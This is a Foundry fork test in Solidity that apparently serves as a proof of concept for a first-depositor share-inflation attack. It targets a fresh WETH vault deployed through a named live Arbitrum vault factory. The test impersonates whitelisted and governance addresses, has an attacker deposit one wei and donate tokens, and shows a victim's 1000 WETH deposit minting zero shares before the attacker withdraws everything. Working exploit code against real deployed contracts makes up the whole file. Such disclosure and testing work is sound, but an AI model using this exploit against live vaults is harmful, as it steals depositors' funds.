// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import { Test, console } from "forge-std/Test.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

interface IVaultFactory {
    function deploy(address storage_, address underlying) external returns (address);
}

interface IVault {
    function deposit(uint256 amount) external returns (uint256);
    function withdraw(uint256 shares) external returns (uint256);
    function totalSupply() external view returns (uint256);
    function underlying() external view returns (address);
    function balanceOf(address) external view returns (uint256);
    function underlyingBalanceWithInvestment() external view returns (uint256);
    function strategy() external view returns (address);
    function investOnDeposit() external view returns (bool);
    function setInvestOnDeposit(bool value) external;
}

/// @notice Deploy a new vault through the live Arbitrum VaultFactory (0.8.26
/// implementation 0x3508...) exactly as the MegaFactory would, then run the
/// first-depositor attack on the fresh, unseeded vault.
contract LiveArbFactoryForkTest is Test {
    string internal constant RPC = "https://arb1.arbitrum.io/rpc";
    address internal constant FACTORY = 0x61d568C11321d12E05959203f00F19E4bd628122;
    address internal constant MEGA_FACTORY = 0x344aECFdB8894E82178Bc45CE35ff7741b6aA527;
    address internal constant STORAGE = 0x88937abfc8C6A88cc70bfc686E4fBba80DE8d329;
    address internal constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;

    IVault internal vault;
    address internal attacker = address(0xA11CE);
    address internal victim = address(0xB0B);

    function setUp() public {
        vm.createSelectFork(RPC);
        // The live MegaFactory is whitelisted on the VaultFactory; impersonate
        // it so the factory's `onlyWhitelisted` check passes.
        vm.prank(MEGA_FACTORY);
        address newVault = IVaultFactory(FACTORY).deploy(STORAGE, WETH);
        vault = IVault(newVault);
        console.log("new vault:", newVault);
    }

    function test_liveArbFactoryNewVaultFirstDepositor() public {
        console.log("chainid:", block.chainid);
        console.log("fork block:", block.number);
        assertEq(vault.totalSupply(), 0, "not unseeded");
        assertEq(vault.underlying(), WETH, "unexpected underlying");
        assertEq(vault.underlyingBalanceWithInvestment(), 0, "not empty");
        console.log("strategy:", vault.strategy());
        console.log("investOnDeposit:", vault.investOnDeposit());
        // A valid governance setting: do not invest on deposit. The first-
        // deposit accounting bug is independent of the invest step.
        vm.prank(0xF066789028fE31D4f53B69B81b328B8218Cc0641);
        vault.setInvestOnDeposit(false);
        console.log("investOnDeposit after:", vault.investOnDeposit());

        uint256 v = 1000 ether;
        uint256 donation = v + 1;

        deal(WETH, attacker, 1 + donation);
        deal(WETH, victim, v);

        vm.startPrank(attacker, attacker);
        IERC20(WETH).approve(address(vault), type(uint256).max);
        (bool d1, bytes memory dret) = address(vault).call(
            abi.encodeWithSignature("deposit(uint256)", uint256(1))
        );
        if (!d1) {
            console.log("deposit revert:");
            console.logBytes(dret);
        }
        require(d1, "first deposit failed");
        IERC20(WETH).transfer(address(vault), donation);
        vm.stopPrank();

        assertEq(vault.totalSupply(), 1, "attacker should hold 1 share");

        vm.startPrank(victim, victim);
        IERC20(WETH).approve(address(vault), v);
        (bool dv,) = address(vault).call(
            abi.encodeWithSignature("deposit(uint256)", v)
        );
        require(dv, "victim deposit failed");
        vm.stopPrank();

        assertEq(vault.balanceOf(victim), 0, "victim minted shares");

        uint256 before = IERC20(WETH).balanceOf(attacker);
        vm.startPrank(attacker, attacker);
        (bool wOk,) = address(vault).call(
            abi.encodeWithSignature("withdraw(uint256)", uint256(1))
        );
        vm.stopPrank();
        require(wOk, "withdraw failed");
        uint256 out = IERC20(WETH).balanceOf(attacker) - before;

        assertEq(out, 2 * v + 2, "attacker redeemed everything");
        assertEq(IERC20(WETH).balanceOf(victim), 0, "victim lost deposit");
        console.log("attacker initial:", 1 + donation);
        console.log("attacker final:  ", out);
    }
}
